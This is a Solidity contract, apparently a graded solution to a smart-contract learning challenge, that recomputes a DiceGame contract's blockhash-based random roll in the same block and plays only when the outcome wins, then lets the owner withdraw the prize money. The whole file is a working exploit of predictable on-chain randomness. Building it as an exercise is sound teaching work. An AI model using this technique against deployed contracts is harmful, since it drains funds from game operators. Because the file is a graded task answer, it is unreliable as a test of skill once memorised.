pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error WithdrawFailed(address to, uint256 amount);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;
    uint256 public constant ROLL_COST = 0.002 ether;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Predict the next DiceGame roll and only play when it wins.
    /// @dev Both contracts run in the same block, so every input of the "random" hash is already known.
    function riggedRoll() external {
        uint256 available = address(this).balance;
        if (available < ROLL_COST) revert NotEnoughETH(ROLL_COST, available);

        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;
        console.log("\t", "   Predicted Roll:", roll);

        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_COST }();
    }

    /// @notice Send ETH held by this contract to `_addr`.
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool success, ) = _addr.call{ value: _amount }("");
        if (!success) revert WithdrawFailed(_addr, _amount);
    }

    /// @dev Accepts funding and the prize paid out by DiceGame.
    receive() external payable {}
}
